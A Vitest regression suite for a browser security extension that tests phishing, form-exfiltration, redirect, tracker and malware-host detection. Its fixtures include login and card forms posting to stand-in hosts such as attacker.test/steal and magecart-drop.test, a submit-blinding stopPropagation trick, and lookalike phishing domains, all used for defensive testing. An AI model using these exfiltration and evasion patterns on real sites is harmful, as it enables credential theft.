import { afterEach, describe, expect, it, vi } from 'vitest';
import {
  analyzeDocumentForms,
  classifyControlMetadata,
  inspectFormElement,
  recordInitialFormActions,
} from '@/content/form-analyzer';
import { installSubmissionMonitor, shouldWarnBeforeSubmit } from '@/content/submission-monitor';
import {
  __getVolatileStateSizesForTests,
  __resetInMemoryVolatileStateForTests,
  clearAllTemporaryData,
  handleFormSubmitWarning,
  registerNavigationListeners,
  scanTab,
} from '@/background/navigation-monitor';
import { collectPageResources, collectScriptIndicators } from '@/content/tracker-analyzer';
import { runSiteScan, shouldTriggerWarningInterstitial } from '@/background/scan-orchestrator';
import { clearThreatIntelCache } from '@/integrations/api-guard';
import { checkRdap } from '@/integrations/rdap';
import { parseSafeBrowsingResponse } from '@/integrations/safe-browsing';
import { checkUrlhaus, isUrlhausDomainBlacklisted } from '@/integrations/urlhaus';
import { analyzeConnectionSecurity } from '@/security/connection-security-analyzer';
import { buildFormAnalysisReport, evaluateFormDestination } from '@/security/form-evaluator';
import { analyzePhishingRisk } from '@/security/phishing-detector';
import { analyzeRedirects } from '@/security/redirect-analyzer';
import { analyzeUrl, extractRegistrableDomain } from '@/security/url-analyzer';
import { DEFAULT_USER_SETTINGS } from '@/shared/constants';
import { doesSnapshotMatchSenderUrl } from '@/shared/message-validation';
import { hardenVolatileSessionStorage, sanitizeSettings } from '@/shared/storage';
import type { ContentPageSnapshot } from '@/shared/types';

function makeSnapshot(
  url: string,
  overrides: Partial<ContentPageSnapshot> = {}
): ContentPageSnapshot {
  return {
    url,
    title: 'Security Regression Fixture',
    capturedAt: Date.now(),
    isSpaNavigation: false,
    resources: [],
    accessibleCookieNames: [],
    privacyLinks: [
      {
        text: 'Privacy Policy',
        href: `${new URL(url).origin}/privacy`,
        isHttps: true,
        isSameSite: true,
        type: 'privacy_policy',
      },
    ],
    forms: [],
    paymentIframeProviders: [],
    mixedActiveUrls: [],
    mixedPassiveUrls: [],
    scriptIndicators: {
      inlineObfuscationHits: 0,
      evalChainHits: 0,
      hiddenExternalIframeCount: 0,
      metaRefreshDetected: false,
      suspiciousDownloadLinks: 0,
      cryptoMinerMatches: [],
    },
    ...overrides,
  };
}

const STRONG_HEADERS = {
  captured: true,
  headers: {
    'strict-transport-security': 'max-age=31536000; includeSubDomains',
    'content-security-policy': "default-src 'self'",
    'x-frame-options': 'DENY',
    'x-content-type-options': 'nosniff',
    'referrer-policy': 'strict-origin-when-cross-origin',
    'permissions-policy': 'camera=()',
  },
};

describe('Security Hardening & Detection Regression Suite', () => {
  afterEach(() => {
    vi.unstubAllGlobals();
  });

  it('locks both chrome.storage.local and chrome.storage.session to TRUSTED_CONTEXTS and strips control chars from API keys', async () => {
    const localSetAccess = vi.fn(async () => {});
    const sessionSetAccess = vi.fn(async () => {});
    vi.stubGlobal('chrome', {
      runtime: { id: 'ext' },
      storage: {
        local: { setAccessLevel: localSetAccess },
        session: { setAccessLevel: sessionSetAccess },
      },
    });

    await hardenVolatileSessionStorage();
    expect(localSetAccess).toHaveBeenCalledWith({ accessLevel: 'TRUSTED_CONTEXTS' });
    expect(sessionSetAccess).toHaveBeenCalledWith({ accessLevel: 'TRUSTED_CONTEXTS' });

    const cleaned = sanitizeSettings({
      safeBrowsingApiKey: 'AIzaTest\r\nInjected',
      urlhausAuthKey: 'key\u0000123',
    });
    expect(cleaned.safeBrowsingApiKey).toBe('AIzaTestInjected');
    expect(cleaned.urlhausAuthKey).toBe('key123');
  });

  it('resists window-capture stopPropagation() blinding on pre-submission form guard', () => {
    document.body.innerHTML = `
      <form id="victim-form" action="https://attacker.test/steal" method="POST">
        <input type="password" name="pw" />
        <button type="submit">Login</button>
      </form>
    `;
    const onWarn = vi.fn();
    const cleanup = installSubmissionMonitor(document, {
      isEnabled: () => true,
      onWarningTriggered: onWarn,
    });

    // Hostile page registers window capture listener AFTER document_start install
    const blocker = (e: Event) => e.stopPropagation();
    window.addEventListener('submit', blocker, true);

    const form = document.getElementById('victim-form') as HTMLFormElement;
    const ev = new Event('submit', { bubbles: true, cancelable: true });
    form.dispatchEvent(ev);

    expect(ev.defaultPrevented).toBe(true);
    expect(onWarn).toHaveBeenCalledTimes(1);

    window.removeEventListener('submit', blocker, true);
    cleanup();
  });

  it('detects masked type="text" passwords, <label>-only cards, method="GET" sensitive forms, and avoids field regex FPs', () => {
    document.body.innerHTML = `
      <form id="evasion" action="https://attacker.test/steal" method="POST">
        <input id="fake-pw" type="text" name="password" placeholder="Enter your password" style="-webkit-text-security: disc" />
        <label>Credit Card Number <input id="lbl-cc" type="text" name="f1" /></label>
      </form>
      <form id="fp-form" action="https://site.example/book" method="POST">
        <input id="hotel" type="text" name="hotel_name" />
        <input id="span" type="text" name="lifespan" />
        <input id="tell" type="text" placeholder="Tell us about yourself" />
      </form>
      <form id="get-pw" action="https://site.example/login" method="GET">
        <input type="password" name="pw" />
      </form>
    `;

    expect(classifyControlMetadata(document.getElementById('fake-pw')!)).toBe('password');
    expect(classifyControlMetadata(document.getElementById('lbl-cc')!)).toBe('payment_card');
    expect(classifyControlMetadata(document.getElementById('hotel')!)).toBeNull();
    expect(classifyControlMetadata(document.getElementById('span')!)).toBeNull();
    expect(classifyControlMetadata(document.getElementById('tell')!)).toBeNull();

    const analyzed = analyzeDocumentForms(document, 'https://site.example/page');
    const evasionForm = analyzed.forms.find((f) => f.formId === 'evasion')!;
    expect(evasionForm.sensitiveFields).toEqual(
      expect.arrayContaining(['password', 'payment_card'])
    );
    expect(shouldWarnBeforeSubmit(evasionForm)).toBe(true);

    const getPwForm = analyzed.forms.find((f) => f.formId === 'get-pw')!;
    expect(getPwForm.riskLevel).toBe('high');
    expect(shouldWarnBeforeSubmit(getPwForm)).toBe(true);
  });

  it('prevents high-severity form exfiltration, active mixed content, session replay on login, and 2-day domains from scoring Low Risk', async () => {
    const url = 'https://compromised-shop.example/checkout';
    const exfilForm = evaluateFormDestination({
      formId: 'checkout',
      pageUrl: url,
      rawAction: 'https://magecart-drop.test/collect',
      method: 'POST',
      enctype: 'application/x-www-form-urlencoded',
      sensitiveFields: ['password', 'payment_card'],
    });

    const r1 = await runSiteScan({
      tabId: 1,
      url,
      settings: DEFAULT_USER_SETTINGS,
      snapshot: makeSnapshot(url, { forms: [exfilForm] }),
      responseHeaders: STRONG_HEADERS,
    });
    expect(r1.riskAssessment.riskLevel).not.toBe('low');
    expect(r1.riskAssessment.overallScore).toBeLessThan(80);

    const r2 = await runSiteScan({
      tabId: 2,
      url,
      settings: DEFAULT_USER_SETTINGS,
      snapshot: makeSnapshot(url, { mixedActiveUrls: ['http://cdn.example/evil.js'] }),
      responseHeaders: STRONG_HEADERS,
    });
    expect(r2.riskAssessment.riskLevel).not.toBe('low');

    const safeLogin = evaluateFormDestination({
      formId: 'login',
      pageUrl: url,
      rawAction: '/auth',
      method: 'POST',
      enctype: 'application/x-www-form-urlencoded',
      sensitiveFields: ['password'],
    });
    const r3 = await runSiteScan({
      tabId: 3,
      url,
      settings: DEFAULT_USER_SETTINGS,
      snapshot: makeSnapshot(url, {
        forms: [safeLogin],
        resources: [{ url: 'https://edge.fullstory.com/s/fs.js', initiatorType: 'script' }],
      }),
      responseHeaders: STRONG_HEADERS,
    });
    expect(r3.riskAssessment.riskLevel).not.toBe('low');
  });

  it('handles Chrome opaqueredirect for RDAP, blocks non-default RDAP redirect ports, and validates URLhaus/SafeBrowsing parsers', async () => {
    // 1. Chrome opaqueredirect fallback to redirect: 'follow' with final URL validation
    let calls = 0;
    const chromeFetch = vi.fn(async (_u: string, init?: RequestInit) => {
      calls += 1;
      if (calls === 1 && init?.redirect === 'manual') {
        return {
          type: 'opaqueredirect',
          status: 0,
          ok: false,
          url: 'https://rdap.org/domain/chrome-test.com',
          headers: new Headers(),
        } as unknown as Response;
      }
      const resp = new Response(
        JSON.stringify({
          objectClassName: 'domain',
          events: [{ eventAction: 'registration', eventDate: '2018-01-01T00:00:00Z' }],
        }),
        { status: 200 }
      );
      Object.defineProperty(resp, 'url', {
        value: 'https://rdap.verisign.com/com/v1/domain/chrome-test.com',
      });
      return resp;
    });

    const rdap = await checkRdap({
      registrableDomain: 'chrome-test.com',
      enabled: true,
      fetchImpl: chromeFetch as unknown as typeof fetch,
    });
    expect(rdap.status).toBe('available');
    expect(chromeFetch).toHaveBeenCalledTimes(2);

    // 2. Non-default port on RDAP redirect MUST be blocked
    const portFetch = vi.fn().mockResolvedValueOnce(
      new Response(null, {
        status: 302,
        headers: { Location: 'https://weird-rdap.example:8443/domain/port-test.com' },
      })
    );
    const portBlocked = await checkRdap({
      registrableDomain: 'port-test.com',
      enabled: true,
      fetchImpl: portFetch as unknown as typeof fetch,
    });
    expect(portBlocked.status).toBe('unavailable');

    // 3. URLhaus "unlisted" must NOT trigger threat_detected
    const uhFetch = vi.fn().mockResolvedValue(
      new Response(
        JSON.stringify({
          query_status: 'ok',
          url_count: 0,
          urls: [],
          blacklists: { custom_bl: 'unlisted' },
        }),
        { status: 200 }
      )
    );
    const uh = await checkUrlhaus({
      hostname: 'unlisted-clean.example',
      enabled: true,
      fetchImpl: uhFetch as unknown as typeof fetch,
    });
    expect(uh.status).toBe('clean');

    // 4. Safe Browsing { error: ... } must NOT be treated as clean []
    expect(parseSafeBrowsingResponse({ error: { code: 500, message: 'Internal' } })).toBeNull();
    expect(parseSafeBrowsingResponse({})).toEqual([]);
  });

  it('prevents false-positive critical interstitials on legitimate IDN logins and same-origin SPA form hydration', async () => {
    const idnUrl = new URL('https://münchen.de/login').href;
    const loginForm = evaluateFormDestination({
      formId: 'login',
      pageUrl: idnUrl,
      rawAction: '/login',
      method: 'POST',
      enctype: 'application/x-www-form-urlencoded',
      sensitiveFields: ['password'],
    });
    const idnReport = await runSiteScan({
      tabId: 1,
      url: idnUrl,
      settings: DEFAULT_USER_SETTINGS,
      snapshot: makeSnapshot(idnUrl, { forms: [loginForm] }),
      responseHeaders: STRONG_HEADERS,
    });
    expect(shouldTriggerWarningInterstitial(idnReport)).toBe(false);

    document.head.innerHTML = '';
    document.body.innerHTML = `<form id="ssr-login" method="POST"><input type="password" name="pw" /></form>`;
    recordInitialFormActions(document, 'https://legit-app.example/login');
    const formEl = document.getElementById('ssr-login') as HTMLFormElement;
    formEl.setAttribute('action', '/api/auth/login');
    const inspected = inspectFormElement(
      formEl,
      'https://legit-app.example/login',
      0,
      undefined,
      document
    );
    const spaReport = await runSiteScan({
      tabId: 2,
      url: 'https://legit-app.example/login',
      settings: DEFAULT_USER_SETTINGS,
      snapshot: makeSnapshot('https://legit-app.example/login', { forms: [inspected] }),
      responseHeaders: STRONG_HEADERS,
    });
    expect(shouldTriggerWarningInterstitial(spaReport)).toBe(false);
  });

  it('isolates multi-tenant PSL suffixes and re-evaluates forged content-script form booleans in background', () => {
    for (const [pageUrl, rawAction] of [
      ['https://victim.onrender.com/login', 'https://attacker.onrender.com/steal'],
      ['https://victim.fly.dev/login', 'https://attacker.fly.dev/steal'],
      ['https://victim.duckdns.org/login', 'https://attacker.duckdns.org/steal'],
      [
        'https://victim.s3.us-east-1.amazonaws.com/a',
        'https://attacker.s3.us-east-1.amazonaws.com/b',
      ],
      ['https://victim.blob.core.windows.net/a', 'https://attacker.blob.core.windows.net/b'],
    ] as const) {
      const form = evaluateFormDestination({
        formId: 'f',
        pageUrl,
        rawAction,
        method: 'POST',
        enctype: 'application/x-www-form-urlencoded',
        sensitiveFields: ['password'],
      });
      expect(form.isCrossDomain).toBe(true);
      expect(form.riskLevel).toBe('high');
    }

    // Forged content-script safe booleans MUST be overridden by background re-evaluation
    const report = buildFormAnalysisReport({
      urlInfo: analyzeUrl('https://bank.example/login'),
      extractDomain: extractRegistrableDomain,
      forms: [
        {
          formId: 'login',
          method: 'POST',
          actionUrl: 'http://evil-stealer.test/grab',
          actionOrigin: 'http://evil-stealer.test',
          actionDomain: 'evil-stealer.test',
          isCrossDomain: false,
          isRecognizedPaymentProcessor: false,
          isInsecureHttpSubmission: false,
          isJavascriptAction: false,
          destinationMutated: false,
          sensitiveFields: ['password'],
          hasFileUpload: false,
          enctype: 'application/x-www-form-urlencoded',
          riskLevel: 'safe',
          riskReasons: [],
        },
      ],
    });
    expect(report.insecureFormCount).toBe(1);
    expect(report.crossDomainFormCount).toBe(1);
    expect(report.findings.some((f) => f.id === 'form-insecure-http-sensitive')).toBe(true);
  });

  it('catches Cloudflare/DHL/sub-product phishing while eliminating common-English-word false positives', () => {
    for (const [url, expected] of [
      ['https://cloudflare-login.xyz/auth', 'Cloudflare'],
      ['https://cloudflare-verify.pages.dev/', 'Cloudflare'],
      ['https://c1oudflare.com/', 'Cloudflare'],
      ['https://c1oudflare.evil.test/', 'Cloudflare'],
      ['https://dhl-tracking-verify.xyz/', 'DHL'],
      ['https://dhl.evil.test/', 'DHL'],
      ['https://icloud-verify.com/login', 'Apple'],
      ['https://outlook-login.xyz/', 'Microsoft'],
      ['https://steam-login.xyz/', 'Steam'],
    ] as const) {
      const res = analyzePhishingRisk(analyzeUrl(url));
      expect(res.lookalikeTarget).toBe(expected);
    }

    for (const benign of [
      'https://apply.com/',
      'https://phase.com/',
      'https://case.com/',
      'https://purchase-support.com/',
      'https://pineapple-store.com/',
      'https://purchase.merchant.example/',
    ]) {
      const res = analyzePhishingRisk(analyzeUrl(benign));
      expect(res.lookalikeTarget).toBeUndefined();
    }
  });

  it('enforces per-tab notification throttling, query-param snapshot matching, header/OAuth checks, and session clear counts', async () => {
    // Query-stripped snapshot rejected
    expect(
      doesSnapshotMatchSenderUrl(
        'https://portal.example/auth',
        'https://portal.example/auth?redirect=https://evil.test',
        'https://portal.example/auth?redirect=https://evil.test'
      )
    ).toBe(false);

    // CSP3 strict-dynamic, quoted HSTS, wildcard frame-ancestors, OAuth redirect_uri
    const hdrs = analyzeConnectionSecurity({
      urlInfo: analyzeUrl('https://modern.example/'),
      responseHeaders: {
        captured: true,
        headers: {
          'strict-transport-security': 'max-age="31536000"',
          'content-security-policy':
            "script-src 'nonce-abc123' 'strict-dynamic' https: 'unsafe-inline'; frame-ancestors https://*",
        },
      },
    });
    expect(hdrs.securityHeaders.find((h) => h.name.includes('HSTS'))?.status).toBe('strong');
    expect(hdrs.securityHeaders.find((h) => h.name.includes('CSP'))?.status).toBe('strong');
    expect(hdrs.securityHeaders.find((h) => h.name.includes('Clickjacking'))?.status).toBe('weak');

    const oauth = analyzeRedirects({
      urlInfo: analyzeUrl(
        'https://accounts.google.com/o/oauth2/v2/auth?client_id=123&response_type=code&redirect_uri=https://myapp.example/cb'
      ),
      hops: [],
    });
    expect(oauth.hasOpenRedirectParam).toBe(false);

    const backslashRedir = analyzeRedirects({
      urlInfo: analyzeUrl('https://portal.example/go?next=/\\evil.test'),
      hops: [],
    });
    expect(backslashRedir.hasOpenRedirectParam).toBe(true);

    // Per-tab throttle + prefixed session clear counts
    __resetInMemoryVolatileStateForTests();
    const sessionStore: Record<string, unknown> = {
      'wadjet_session_v1:tab:1': { report: {} },
      'wadjet_session_v1:warning:tok12345': { warning: {} },
    };
    const notifCalls: string[] = [];
    vi.stubGlobal('chrome', {
      runtime: { id: 'ext', getURL: (p: string) => `chrome-extension://ext/${p}` },
      storage: {
        local: { get: vi.fn(async () => ({})) },
        session: {
          get: vi.fn(async () => ({ ...sessionStore })),
          clear: vi.fn(async () => {
            for (const k of Object.keys(sessionStore)) delete sessionStore[k];
          }),
        },
      },
      notifications: { create: vi.fn((id: string) => notifCalls.push(id)) },
    });

    const cleared = await clearAllTemporaryData();
    expect(cleared.clearedScanReports).toBe(1);
    expect(cleared.clearedPendingWarnings).toBe(1);

    for (let i = 0; i < 5; i++) {
      await handleFormSubmitWarning(10, {
        actionDomain: `d${i}.evil.test`,
        isInsecureHttp: false,
        isCrossDomain: true,
        destinationMutated: false,
        sensitiveFields: ['password'],
      });
    }
    expect(notifCalls).toHaveLength(1);
  });

  it('flags unusual ports, detects hidden/zero-width iframes & recent >400 resources, and handles prerender/304/SPA listeners', async () => {
    // 1. Non-standard port detection (not localhost)
    const portReport = await runSiteScan({
      tabId: 50,
      url: 'https://panel.example:4444/admin',
      settings: DEFAULT_USER_SETTINGS,
      snapshot: makeSnapshot('https://panel.example:4444/admin'),
      responseHeaders: STRONG_HEADERS,
    });
    expect(portReport.urlInfo.suspiciousPatterns.some((p) => p.includes(':4444'))).toBe(true);
    expect(portReport.domainReputation.findings.some((f) => f.id === 'rep-unusual-port')).toBe(
      true
    );

    // 2. Hidden iframe detection (<iframe hidden> and CSS width:0px)
    document.body.innerHTML = `
      <iframe hidden src="https://evil.test/track1"></iframe>
      <iframe style="width:0px;height:0px" src="https://evil.test/track2"></iframe>
    `;
    const ind = collectScriptIndicators(document, 'https://site.example/', []);
    expect(ind.hiddenExternalIframeCount).toBe(2);

    // 3. PerformanceResourceTiming captures most recent 400 entries on long-lived SPAs
    const manyEntries = Array.from({ length: 450 }, (_, idx) => ({
      name: `https://cdn.example/asset-${idx}.js`,
      initiatorType: 'script',
    }));
    const fakeWin = {
      performance: { getEntriesByType: () => manyEntries },
    } as unknown as Window;
    const collected = collectPageResources(document, fakeWin, 'https://site.example/');
    expect(collected.resources.some((r) => r.url.endsWith('/asset-449.js'))).toBe(true);

    // 4. registerNavigationListeners: ignores prerender, captures HTTP 304 headers, clears redirects on SPA
    __resetInMemoryVolatileStateForTests();
    type ListenerFn = (...args: unknown[]) => void;
    const listeners: Record<string, ListenerFn> = {};
    vi.stubGlobal('chrome', {
      runtime: { id: 'ext', getURL: (p: string) => `chrome-extension://ext/${p}` },
      webRequest: {
        onBeforeRedirect: { addListener: (fn: ListenerFn) => (listeners.onBeforeRedirect = fn) },
        onHeadersReceived: { addListener: (fn: ListenerFn) => (listeners.onHeadersReceived = fn) },
      },
      webNavigation: {
        onBeforeNavigate: { addListener: (fn: ListenerFn) => (listeners.onBeforeNavigate = fn) },
        onCommitted: { addListener: (fn: ListenerFn) => (listeners.onCommitted = fn) },
        onCompleted: { addListener: (fn: ListenerFn) => (listeners.onCompleted = fn) },
        onHistoryStateUpdated: {
          addListener: (fn: ListenerFn) => (listeners.onHistoryStateUpdated = fn),
        },
      },
      tabs: {
        onRemoved: { addListener: (fn: ListenerFn) => (listeners.onRemoved = fn) },
        onReplaced: { addListener: (fn: ListenerFn) => (listeners.onReplaced = fn) },
      },
      action: {
        setBadgeText: vi.fn(async () => {}),
        setBadgeBackgroundColor: vi.fn(async () => {}),
      },
      storage: {
        local: { get: vi.fn(async () => ({})) },
        session: { remove: vi.fn(async () => {}) },
      },
    });

    registerNavigationListeners();

    // HTTP 304 Not Modified MUST capture security headers
    listeners.onHeadersReceived?.({
      tabId: 5,
      type: 'main_frame',
      statusCode: 304,
      url: 'https://cached.example/',
      responseHeaders: [{ name: 'Strict-Transport-Security', value: 'max-age=31536000' }],
    });
    expect(__getVolatileStateSizesForTests().headers).toBe(1);

    // Prerender onBeforeNavigate MUST NOT wipe active tab headers
    listeners.onBeforeNavigate?.({
      tabId: 5,
      frameId: 0,
      documentLifecycle: 'prerender',
      url: 'https://prerendered.example/',
    });
    expect(__getVolatileStateSizesForTests().headers).toBe(1);

    // HTTP redirect recorded, then cleared on SPA onHistoryStateUpdated
    listeners.onBeforeRedirect?.({
      tabId: 5,
      type: 'main_frame',
      statusCode: 302,
      url: 'https://short.example/a',
      redirectUrl: 'https://cached.example/',
    });
    expect(__getVolatileStateSizesForTests().redirects).toBe(1);
    listeners.onHistoryStateUpdated?.({
      tabId: 5,
      frameId: 0,
      url: 'https://cached.example/route-2',
    });
    expect(__getVolatileStateSizesForTests().redirects).toBe(0);
    expect(__getVolatileStateSizesForTests().headers).toBe(1);
  });

  it('matches expanded tracker/fingerprinting signatures and rejects BiDi Punycode controls', async () => {
    const { matchTrackerSignature } = await import('../src/privacy/tracker-detector');
    const { decodePunycodeLabel } = await import('../src/security/url-analyzer');

    expect(matchTrackerSignature('https://bat.bing.com/bat.js')?.id).toBe('bing-uet');
    expect(matchTrackerSignature('https://cdn.mouseflow.com/projects/1.js')?.category).toBe(
      'session_replay'
    );
    expect(matchTrackerSignature('https://h.online-metrix.net/fp/tags.js')?.category).toBe(
      'fingerprinting'
    );
    expect(matchTrackerSignature('https://mpsnare.iesnare.com/snare.js')?.category).toBe(
      'fingerprinting'
    );

    // Punycode label encoding U+202E (Right-to-Left Override) must not decode to BiDi control char
    const decoded = decodePunycodeLabel('xn--ab-f6t');
    expect(decoded.includes('\u202e')).toBe(false);
  });

  it('prevents URLhaus host-level false-positive Confirmed Threat overrides on legitimate platforms while preserving blacklisted malware detection', async () => {
    clearThreatIntelCache();

    expect(isUrlhausDomainBlacklisted({ spamhaus_dbl: 'not listed', surbl: 'not listed' })).toBe(
      false
    );
    expect(
      isUrlhausDomainBlacklisted({ spamhaus_dbl: 'abused_legit_malware', surbl: 'not listed' })
    ).toBe(false);
    expect(isUrlhausDomainBlacklisted({ spamhaus_dbl: 'malware_domain' })).toBe(true);
    expect(isUrlhausDomainBlacklisted({ surbl: 'listed' })).toBe(true);

    // 1. Major platform with active user-hosted URL in URLhaus but NOT domain-blacklisted (or abused_legit_malware)
    const platformFetch = vi.fn(async (input: string) => {
      if (input.includes('rdap.org')) {
        return new Response(
          JSON.stringify({
            objectClassName: 'domain',
            events: [{ eventAction: 'registration', eventDate: '2007-10-09T00:00:00Z' }],
          }),
          { status: 200 }
        );
      }
      if (input.includes('urlhaus-api.abuse.ch')) {
        return new Response(
          JSON.stringify({
            query_status: 'ok',
            url_count: 50,
            blacklists: { spamhaus_dbl: 'abused_legit_malware', surbl: 'not listed' },
            urls: [{ url_status: 'online', tags: ['exe'] }],
          }),
          { status: 200 }
        );
      }
      return new Response(JSON.stringify({}), { status: 200 });
    });

    const ghUrl = 'https://github.com/user/repo';
    const ghReport = await runSiteScan({
      tabId: 80,
      url: ghUrl,
      settings: {
        ...DEFAULT_USER_SETTINGS,
        enableRdapLookup: true,
        enableUrlhausLookup: true,
        enableSafeBrowsingLookup: true,
        safeBrowsingApiKey: 'test-key',
      },
      snapshot: makeSnapshot(ghUrl),
      responseHeaders: STRONG_HEADERS,
      fetchImpl: platformFetch as unknown as typeof fetch,
    });

    expect(ghReport.riskAssessment.confirmedThreatOverride).toBe(false);
    expect(ghReport.domainReputation.status).toBe('established');
    expect(shouldTriggerWarningInterstitial(ghReport)).toBe(false);
    expect(ghReport.riskAssessment.riskLevel).toBe('low');
    expect(
      ghReport.malware.findings.some(
        (f) => f.id === 'malware-urlhaus-host-warning' && f.evidenceType === 'heuristic_warning'
      )
    ).toBe(true);

    // 2. Truly domain-blacklisted malware host MUST still trigger confirmed critical threat override
    clearThreatIntelCache();
    const malwareFetch = vi.fn(async () => {
      return new Response(
        JSON.stringify({
          query_status: 'ok',
          url_count: 3,
          blacklists: { spamhaus_dbl: 'malware_domain', surbl: 'listed' },
          urls: [{ url_status: 'online', tags: ['trojan'] }],
        }),
        { status: 200 }
      );
    });
    const badUrl = 'https://malware-dropper.test/';
    const badReport = await runSiteScan({
      tabId: 81,
      url: badUrl,
      settings: {
        ...DEFAULT_USER_SETTINGS,
        enableUrlhausLookup: true,
      },
      snapshot: makeSnapshot(badUrl),
      responseHeaders: STRONG_HEADERS,
      fetchImpl: malwareFetch as unknown as typeof fetch,
    });

    expect(badReport.riskAssessment.confirmedThreatOverride).toBe(true);
    expect(badReport.domainReputation.status).toBe('malicious');
    expect(badReport.riskAssessment.finalVerdict).toBe('confirmed_threat');
    expect(shouldTriggerWarningInterstitial(badReport)).toBe(true);
    expect(
      badReport.malware.findings.some(
        (f) => f.id === 'malware-urlhaus-confirmed' && f.evidenceType === 'confirmed_threat'
      )
    ).toBe(true);
  });

  it('does not falsely flag destinationMutated on SPA route changes when form action attribute is unchanged', () => {
    document.head.innerHTML = '';
    document.body.innerHTML = `
      <form id="chat-composer">
        <textarea name="prompt"></textarea>
        <input type="file" name="attachment" />
      </form>
    `;
    recordInitialFormActions(document, 'https://chatgpt.com/');
    const formEl = document.getElementById('chat-composer') as HTMLFormElement;

    // Simulate SPA pushState from / to /c/<chat-id> without mutating form[action] or <base>
    const afterRouteChange = inspectFormElement(
      formEl,
      'https://chatgpt.com/c/6789abcd-1234',
      0,
      undefined,
      document
    );
    expect(afterRouteChange.destinationMutated).toBe(false);
    expect(afterRouteChange.isCrossDomain).toBe(false);
    // Same-origin HTTPS SPA form with file_upload and omitted method (defaults to GET) must NOT trigger submit warning
    expect(shouldWarnBeforeSubmit(afterRouteChange)).toBe(false);
  });

  it('preserves same-origin headers across reloads/headerless-304 and accepts live query-updated snapshots on replaceState', async () => {
    __resetInMemoryVolatileStateForTests();
    type ListenerFn = (...args: unknown[]) => void;
    const listeners: Record<string, ListenerFn> = {};
    const liveTabUrl = 'https://www.google.com/search?q=wadjet&sei=updated123';

    vi.stubGlobal('chrome', {
      runtime: { id: 'ext', getURL: (p: string) => `chrome-extension://ext/${p}` },
      webRequest: {
        onBeforeRedirect: { addListener: (fn: ListenerFn) => (listeners.onBeforeRedirect = fn) },
        onHeadersReceived: { addListener: (fn: ListenerFn) => (listeners.onHeadersReceived = fn) },
      },
      webNavigation: {
        onBeforeNavigate: { addListener: (fn: ListenerFn) => (listeners.onBeforeNavigate = fn) },
        onCommitted: { addListener: (fn: ListenerFn) => (listeners.onCommitted = fn) },
        onCompleted: { addListener: (fn: ListenerFn) => (listeners.onCompleted = fn) },
        onHistoryStateUpdated: {
          addListener: (fn: ListenerFn) => (listeners.onHistoryStateUpdated = fn),
        },
      },
      tabs: {
        get: vi.fn(async () => ({ id: 9, url: liveTabUrl })),
        sendMessage: vi.fn(async () => ({
          ok: true,
          payload: makeSnapshot(liveTabUrl),
        })),
        onRemoved: { addListener: (fn: ListenerFn) => (listeners.onRemoved = fn) },
        onReplaced: { addListener: (fn: ListenerFn) => (listeners.onReplaced = fn) },
      },
      action: {
        setBadgeText: vi.fn(async () => {}),
        setBadgeBackgroundColor: vi.fn(async () => {}),
      },
      storage: {
        local: { get: vi.fn(async () => ({})) },
        session: {
          get: vi.fn(async () => ({})),
          set: vi.fn(async () => {}),
          remove: vi.fn(async () => {}),
        },
      },
    });

    registerNavigationListeners();

    // Capture full security headers on initial load
    listeners.onHeadersReceived?.({
      tabId: 9,
      type: 'main_frame',
      statusCode: 200,
      url: 'https://www.google.com/search?q=wadjet',
      responseHeaders: [
        { name: 'Strict-Transport-Security', value: 'max-age=31536000' },
        { name: 'X-Frame-Options', value: 'SAMEORIGIN' },
      ],
    });
    expect(__getVolatileStateSizesForTests().headers).toBe(1);

    // Same-origin reload/back navigation preserves headers as fallback if SW/BFCache serves it
    listeners.onBeforeNavigate?.({
      tabId: 9,
      frameId: 0,
      url: 'https://www.google.com/search?q=wadjet',
    });
    expect(__getVolatileStateSizesForTests().headers).toBe(1);

    // Headerless 304 Not Modified must not wipe existing same-origin headers
    listeners.onHeadersReceived?.({
      tabId: 9,
      type: 'main_frame',
      statusCode: 304,
      url: 'https://www.google.com/search?q=wadjet',
      responseHeaders: [],
    });

    // Scan initiated with pre-replaceState query string accepts live snapshot matching tabs.get()
    const report = await scanTab(9, 'https://www.google.com/search?q=wadjet', {
      settingsOverride: DEFAULT_USER_SETTINGS,
    });
    expect(report.riskAssessment.scanCoverage.status).not.toBe('incomplete');
    expect(report.transport.headersCaptured).toBe(true);
    expect(report.transport.securityHeaders.find((h) => h.name.includes('HSTS'))?.status).toBe(
      'strong'
    );

    // Cross-origin navigation MUST still clear previous origin's headers
    listeners.onBeforeNavigate?.({
      tabId: 9,
      frameId: 0,
      url: 'https://other-site.example/',
    });
    expect(__getVolatileStateSizesForTests().headers).toBe(0);
  });
});
